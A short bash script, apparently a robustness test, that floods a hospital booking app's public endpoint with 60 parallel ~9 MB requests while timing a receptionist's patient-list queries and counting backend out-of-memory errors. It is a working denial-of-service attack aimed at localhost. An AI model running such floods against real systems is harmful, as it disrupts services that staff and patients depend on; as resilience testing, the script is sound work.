#!/usr/bin/env bash
# Stranger sends 60 parallel ~9 MB booking requests through the web app (its 10 MB body cap) while a signed-in
# receptionist keeps opening the patient list. Prints the receptionist's results and the number of new heap-OOMs.
#   ./oom_with_staff.sh <web-base> <backend-log> <cookie-jar>
WEB="${1:-http://localhost:3009}"; LOG="${2:-/tmp/app-secrobust-backend.log}"; JAR="${3:-/tmp/sr-reception.jar}"
N0=$(grep -c OutOfMemoryError "$LOG")
python3 -I "$(dirname "$0")/bigbody.py" "$WEB/api/public/hospitals/PHC/bookings" 2300000 60 name,reason,website,language > /tmp/sr-oom-attack.txt 2>&1 &
A=$!
for i in $(seq 1 20); do
  curl -s -m 20 -o /dev/null -w "receptionist /api/patients: %{http_code} in %{time_total}s\n" -b "$JAR" "$WEB/api/patients?q=pa"
  sleep 2
done
wait $A
echo "attack results:"; cut -c1-12 /tmp/sr-oom-attack.txt | sort | uniq -c
echo "new OutOfMemoryError in backend log: $(( $(grep -c OutOfMemoryError "$LOG") - N0 ))"
